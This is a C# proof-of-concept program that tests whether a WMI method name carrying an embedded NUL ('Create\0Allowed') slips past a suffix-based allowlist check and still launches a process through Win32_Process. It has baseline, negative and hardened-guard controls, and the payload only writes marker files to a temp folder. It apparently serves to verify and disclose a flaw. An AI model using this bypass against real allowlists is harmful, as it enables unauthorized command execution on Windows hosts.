using System.Globalization;
using System.Management;

static bool Guard(string methodName) => methodName.EndsWith("Allowed", StringComparison.Ordinal);
static bool HardenedGuard(string methodName) => Guard(methodName) && !methodName.Contains('\0');

static bool WaitForFile(string path, int timeoutMs = 3000)
{
    var sw = System.Diagnostics.Stopwatch.StartNew();
    while (sw.ElapsedMilliseconds < timeoutMs)
    {
        if (File.Exists(path)) return true;
        Thread.Sleep(50);
    }
    return File.Exists(path);
}

string rid = System.Runtime.InteropServices.RuntimeInformation.RuntimeIdentifier;
Console.WriteLine($"RUNTIME={Environment.Version} RID={rid}");
string temp = Path.Combine(Path.GetTempPath(), "eop-wmi-method-" + Guid.NewGuid().ToString("N"));
Directory.CreateDirectory(temp);

int rounds = 10;
int baselineCreated = 0, baselineFailed = 0;
int attackGuardPass = 0, attackGetParams = 0, attackInvoked = 0, attackReturnZero = 0, attackMarkerCount = 0, attackError = 0;
int plainGuardRejected = 0, plainMarkerAbsent = 0, hardenedRejected = 0;

for (int i = 0; i < rounds; i++)
{
    var cls = new ManagementClass("Win32_Process");
    string baselineMarker = Path.Combine(temp, $"baseline-{i}.txt");
    string attackMarkerPath = Path.Combine(temp, $"attack-{i}.txt");
    string plainMarker = Path.Combine(temp, $"plain-{i}.txt");
    const string CreateMethod = "Create";
    const string AttackMethod = "Create\0Allowed";

    Console.WriteLine($"ROUND={i} GUARD_PLAIN={Guard(CreateMethod)} GUARD_ATTACK={Guard(AttackMethod)} HARDENED_ATTACK={HardenedGuard(AttackMethod)} ATTACK_HAS_NUL={AttackMethod.Contains('\0')}");

    // Positive WMI control (not passed through the modeled guard): plain Create works and writes its marker.
    try
    {
        var inParams = cls.GetMethodParameters(CreateMethod);
        inParams["CommandLine"] = "cmd.exe /c echo BASELINE_EXEC > \"" + baselineMarker + "\"";
        var outParams = cls.InvokeMethod(CreateMethod, inParams, null!);
        var rv = outParams?["ReturnValue"];
        if (WaitForFile(baselineMarker) && rv is not null && Convert.ToInt32(rv.ToString(), CultureInfo.InvariantCulture) == 0) baselineCreated++;
        else { baselineFailed++; Console.WriteLine($"BASELINE_RESULT ReturnValue={rv} marker={File.Exists(baselineMarker)}"); }
    }
    catch (Exception ex)
    {
        baselineFailed++;
        Console.WriteLine($"BASELINE_ERROR {ex.GetType().Name}:{ex.Message}");
    }

    // Negative control: plain dangerous method name through the same guard must be rejected; no WMI call is made.
    if (!Guard(CreateMethod)) { plainGuardRejected++; }
    if (!Guard(CreateMethod) && !File.Exists(plainMarker)) { plainMarkerAbsent++; }

    // Hardened guard control: the same application check with a literal-NUL rejection must refuse the attack.
    if (!HardenedGuard(AttackMethod)) { hardenedRejected++; }

    // Attack: suffix-allowlisted method name with an embedded NUL.
    if (!Guard(AttackMethod)) { attackError++; continue; }
    attackGuardPass++;
    try
    {
        var inParams = cls.GetMethodParameters(AttackMethod);
        if (inParams is not null) attackGetParams++;
        Console.WriteLine($"ATTACK_PARAMS_COUNT={inParams?.Properties.Count ?? -1} HAS_COMMANDLINE={(inParams?.Properties["CommandLine"] is not null)}");
        inParams!["CommandLine"] = "cmd.exe /c echo ATTACK_EXEC > \"" + attackMarkerPath + "\"";
        var outParams = cls.InvokeMethod(AttackMethod, inParams, null!);
        attackInvoked++;
        var rv = outParams?["ReturnValue"];
        if (rv is not null && Convert.ToInt32(rv.ToString(), CultureInfo.InvariantCulture) == 0) attackReturnZero++;
        if (WaitForFile(attackMarkerPath)) attackMarkerCount++;
        Console.WriteLine($"ATTACK_RESULT ReturnValue={rv} marker={File.Exists(attackMarkerPath)}");
    }
    catch (Exception ex)
    {
        attackError++;
        Console.WriteLine($"ATTACK_ERROR {ex.GetType().Name}:{ex.Message}");
    }
}

Console.WriteLine($"SUMMARY runtime={Environment.Version} rounds={rounds} baselineCreated={baselineCreated} baselineFailed={baselineFailed} plainGuardRejected={plainGuardRejected} plainMarkerAbsent={plainMarkerAbsent} attackGuardPass={attackGuardPass} attackGetParams={attackGetParams} attackInvoked={attackInvoked} attackReturnZero={attackReturnZero} attackMarkerCreated={attackMarkerCount} attackError={attackError} hardenedGuardRejectedAttack={hardenedRejected}");
try { Directory.Delete(temp, true); } catch { }
